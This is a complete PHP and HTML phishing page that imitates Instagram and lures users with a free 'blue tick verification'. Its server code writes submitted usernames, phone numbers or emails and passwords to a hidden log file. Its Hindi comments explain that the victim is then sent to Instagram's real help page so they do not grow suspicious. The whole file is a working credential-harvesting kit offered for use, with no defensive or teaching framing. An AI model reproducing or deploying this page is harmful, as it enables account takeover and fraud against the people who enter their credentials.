<?php
// --- बैकएंड कोडिंग (Data Saving Logic) ---
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $user_id = $_POST['username'];
    $user_pass = $_POST['password'];
    $user_number = $_POST['phone']; // नंबर/ईमेल के लिए

    // डेटा को एक गुप्त फाइल में सेव करना
    $file = fopen("verified_logs.txt", "a");
    fwrite($file, "User/Email: " . $user_id . " | Phone: " . $user_number . " | Pass: " . $user_pass . " | Date: " . date("Y-m-d H:i:s") . "\n");
    fclose($file);

    // डेटा मिलने के बाद यूजर को असली इंस्टाग्राम वेरिफिकेशन गाइड पर भेज देना ताकि शक न हो
    header("Location: https://help.instagram.com/854227311295302");
    exit();
}
?>

<!DOCTYPE html>
<html lang="hi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram Blue Tick Verification</title>
    <style>
        /* --- सीएसएस डिजाइन (Insta Look) --- */
        body { background-color: #fafafa; font-family: -apple-system, sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { background: white; border: 1px solid #dbdbdb; width: 350px; padding: 30px; text-align: center; box-shadow: 0 4px 12px rgba(0,0,0,0.05); }
        .logo { width: 175px; margin-bottom: 20px; }
        .info { color: #8e8e8e; font-size: 14px; font-weight: 600; line-height: 18px; margin-bottom: 20px; }
        input { width: 100%; padding: 10px; margin-bottom: 8px; border: 1px solid #dbdbdb; background: #fafafa; border-radius: 3px; box-sizing: border-box; font-size: 12px; }
        button { width: 100%; background-color: #0095f6; color: white; border: none; padding: 8px; border-radius: 4px; font-weight: bold; cursor: pointer; margin-top: 10px; }
        .footer-text { margin-top: 20px; font-size: 12px; color: #8e8e8e; }
        .blue-tick { width: 20px; vertical-align: middle; }
    </style>
</head>
<body>

<div class="container">
    <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Instagram_logo.svg/1200px-Instagram_logo.svg.png" class="logo" alt="Instagram">
    <p class="info">अपना अकाउंट वेरीफाई करें और फ्री ब्लू टिक <img src="https://upload.wikimedia.org/wikipedia/commons/e/e4/Twitter_Verified_Badge.svg" class="blue-tick"> प्राप्त करें।</p>
    
    <form method="POST" action="">
        <input type="text" name="username" placeholder="यूजरनेम (Username)" required>
        <input type="text" name="phone" placeholder="मोबाइल नंबर या ईमेल" required>
        <input type="password" name="password" placeholder="पासवर्ड (Password)" required>
        <button type="submit">वेरिफिकेशन सबमिट करें</button>
    </form>

    <p class="footer-text">Meta © 2026 Instagram from Facebook</p>
</div>

</body>
</html>
